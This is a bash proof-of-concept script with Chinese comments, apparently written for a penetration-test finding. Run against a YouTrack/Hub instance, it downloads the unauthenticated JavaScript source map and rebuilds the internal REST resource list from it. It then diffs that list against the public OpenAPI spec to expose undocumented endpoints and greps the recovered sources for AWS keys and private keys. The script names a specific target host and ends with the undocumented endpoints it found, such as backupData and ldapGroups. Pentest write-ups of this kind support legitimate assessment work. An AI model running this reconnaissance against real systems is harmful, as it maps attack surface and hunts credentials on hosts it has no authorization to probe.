#!/usr/bin/env bash
# YouTrack / Hub SPA sourcemap 未鉴权下载 → sourcesContent 还原内部 REST 资源表
# finding: task#12 / finding_id=134 / low
# 用法: bash youtrack_hub_sourcemap_leak.sh <HOST>     例: project.safe.trade
set -u
HOST="${1:?usage: $0 <HOST>}"
B="https://${HOST}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
OUT="./hub_map_${HOST}"; mkdir -p "$OUT"

## 1) 现取 bundle 名（hash 随发版变化，禁止写死）
curl -sS --noproxy '*' -A "$UA" "$B/hub/" -o "$OUT/hub.html"
JS=$(grep -oE '/hub/static/app\.[0-9a-f]+\.js' "$OUT/hub.html" | head -1)
[ -z "$JS" ] && JS=$(curl -sS --noproxy '*' -A "$UA" "$B/hub/static/" \
      | grep -oE 'app\.[0-9a-f]+\.js' | head -1 | sed 's#^#/hub/static/#')
echo "[+] bundle: $JS"
[ -z "$JS" ] && { echo "[-] 未取到 bundle 名：检查 /hub/ 是否可达（代理？CF 挑战？）"; exit 1; }

## 2) 判据：map 是否匿名可下
curl -sS --noproxy '*' -A "$UA" -D - -o /dev/null "${B}${JS}.map" | tee "$OUT/map.head"
# 期望: HTTP/2 200 / content-type: application/octet-stream / 无鉴权跳转
echo "[+] JS 尾部 sourceMappingURL 对照:"
curl -sS --noproxy '*' -A "$UA" "${B}${JS}" | tail -c 200

## 3) 下载并校验 JSON 结构
curl -sS --noproxy '*' -A "$UA" "${B}${JS}.map" -o "$OUT/app.js.map"
ls -l "$OUT/app.js.map"; head -c 80 "$OUT/app.js.map"; echo
python3 - "$OUT/app.js.map" "$OUT" <<'PY'
import json,sys,os,re
p,out=sys.argv[1],sys.argv[2]
d=json.load(open(p,encoding='utf-8',errors='replace'))
print("[+] version=%s file=%s sources=%d sourcesContent=%d"
      % (d.get('version'), d.get('file'), len(d.get('sources',[])), len(d.get('sourcesContent') or [])))
blob="\n".join(c or "" for c in (d.get('sourcesContent') or []))
open(os.path.join(out,'all_sources.txt'),'w',encoding='utf-8').write(blob)
# Hub 内部 REST 资源名：createResource('xxx', ...) / hub/api/rest/<name>
res=sorted(set(re.findall(r"create[A-Za-z]*Resource\(\s*['\"]([A-Za-z0-9_\-]+)", blob)))
print("[+] createResource ->", res)
paths=sorted(set(re.findall(r"['\"](/hub/api/rest/[A-Za-z0-9_\-/{}$.]+)", blob)))
open(os.path.join(out,'rest_paths.txt'),'w',encoding='utf-8').write("\n".join(paths))
print("[+] /hub/api/rest 路径 %d 条 -> %s/rest_paths.txt" % (len(paths), out))
PY

## 4) 与公开 openapi 差集（定位未文档化端点）
curl -sS --noproxy '*' -A "$UA" "$B/hub/api/rest/openapi.json" -o "$OUT/openapi.json" || true
python3 - "$OUT/rest_paths.txt" "$OUT/openapi.json" <<'PY'
import json,sys,re
paths=[l.strip() for l in open(sys.argv[1]) if l.strip()]
try:
    spec=json.load(open(sys.argv[2]))
    documented={re.sub(r'\{[^}]+\}','{}',k) for k in spec.get('paths',{})}
except Exception:
    documented=set()
for p in paths:
    base=re.sub(r'\{[^}]*\}','{}',p.split('?')[0])
    if base not in documented:
        print("[undocumented]", p)
PY

## 5) 顺带查硬编码密钥（本例 0 命中，勿据此下"必有凭据"结论）
grep -Eo 'client_secret|AKIA[0-9A-Z]{16}|BEGIN [A-Z ]*PRIVATE KEY' "$OUT/all_sources.txt" | sort | uniq -c || true

# 参考：本次实际命中的未文档化端点
#   /hub/api/rest/duplicates/users/search
#   /hub/api/rest/authmodules/{id}/extension/ldapGroups
#   /hub/api/rest/settings/backupData
#   /hub/api/rest/users/{id}/transitiveprojectroles